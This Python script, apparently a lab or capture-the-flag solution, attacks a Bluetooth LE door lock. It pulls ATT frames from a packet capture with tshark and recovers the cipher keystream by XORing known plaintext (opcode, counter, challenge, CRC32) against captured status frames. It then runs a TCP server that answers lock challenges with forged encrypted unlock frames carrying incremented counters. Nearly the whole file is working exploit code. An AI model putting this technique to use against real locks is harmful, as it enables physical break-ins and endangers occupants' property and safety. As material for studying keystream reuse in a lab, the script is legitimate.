import re
import socket 
import threading 
import subprocess
from collections import defaultdict
import zlib

#handles read from the capture
CHALLANGE_HANDLE = 0x0022
COMMAND_HANDLE = 0x0025
STATUS_HANDLE = 0x0027

OPCODE_UNLOCK = 0x01

def obtain_key():

    #extract the frames carrying a value excluding the CCCD write
    result = subprocess.run(
        [
            "/Applications/Wireshark.app/Contents/MacOS/tshark","-2", "-r", "capture-8.pcap",
            "-Y", 'btatt.value && !(btatt.opcode == 0x12 && btatt.handle == 0x0023)',
            "-T", "fields",
            "-e", "btle.access_address",
            "-e", "btatt.opcode",
            "-e", "btatt.value",
            "-E", "separator=,",
        ],
        capture_output=True, text=True,
    )

    rows = result.stdout

    # group the values by connection access address
    connections = defaultdict(list)
    for row in rows.splitlines():
        if row != "":
            row_values = row.split(",")
            access_address = row_values[0].strip()
            value = row_values[2].strip()
            connections[access_address].append(value)

    key = b""    
    max_counter = 0
    opcode_unlock = None

    for n,(k,(c_hex,ch_hex,cm_hex,st_hex)) in enumerate(connections.items()):
        new_counter = int.from_bytes(bytes.fromhex(c_hex),"little") + 1
        if new_counter > max_counter:
            max_counter = new_counter
        new_counter_b = new_counter.to_bytes(2,"little")
        challenge = bytes.fromhex(ch_hex)
        command = bytes.fromhex(cm_hex)
        status = bytes.fromhex(st_hex)

        #the full plaintext is known
        plaintext = bytes([0x00])+ new_counter_b + challenge
        crc_int = zlib.crc32(plaintext) & 0xffffffff
        plaintext += crc_int.to_bytes(4,"little")

        key = bytes(a ^ b for a,b in zip(status,plaintext))
        print(hex(command[0] ^ key[0])) #opcode

    return key,max_counter.to_bytes(2,"little")

#build a complete encrypted command frame
def build_frame(key, counter,op_unlock, challenge):
    plaintext = op_unlock + counter.to_bytes(2, "little") + challenge
    crc_int = zlib.crc32(plaintext) & 0xffffffff
    plaintext += crc_int.to_bytes(4,"little")
    return bytes(a ^ b for a,b in zip(plaintext,key))

bind_ip = "10.8.0.14" 
bind_port = 9101

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM) 
server.bind((bind_ip, bind_port)) 
server.listen(5) 

print(f"[+] Listening on port {bind_ip} : {bind_port}")                            

#client handling thread
def handle_client(client_socket,key, counter): 
    buffer = b""
    while True:

        request = client_socket.recv(1024) 

        if not request:          # client closed the connection
            break
        buffer += request

        print(f"[+] Recieved: {request}") 

        # process every complete line in the buffer
        while b"\n" in buffer:
            line, buffer = buffer.split(b"\n", 1)
            str_command = line.decode("utf-8").rstrip("\r")

            if str_command == "":
                continue
            cmd, handle, frame = str_command.split(" ")

            if cmd != "NOTIFY":
                continue
            else:
                if int(handle,16) == CHALLANGE_HANDLE:
                    #build the unlock frame and send it
                    new_frame = build_frame(key,counter,bytes([OPCODE_UNLOCK]),bytes.fromhex(frame))
                    response = f"WRITE 0x{COMMAND_HANDLE:04x} {new_frame.hex()}\n"

                    client_socket.send(response.encode()) 
                elif int(handle,16) == STATUS_HANDLE:
                    status_opcode = bytes.fromhex(frame)[0]
                    if status_opcode ^ key[0] == 0x00:
                        print("Door unlocked")
        
    client_socket.close()

key, b_counter = obtain_key()
counter = int.from_bytes(b_counter,"little") + 1 #start from the highest counter the lock has seen + 1
while True: 
    client, addr = server.accept() 
    print(f"[+] Accepted connection from: {addr[0]}:{addr[1]}")

    client_handler = threading.Thread(target=handle_client, args=(client,key, counter))
    counter += 1 #increase the count on every connection
    client_handler.start() 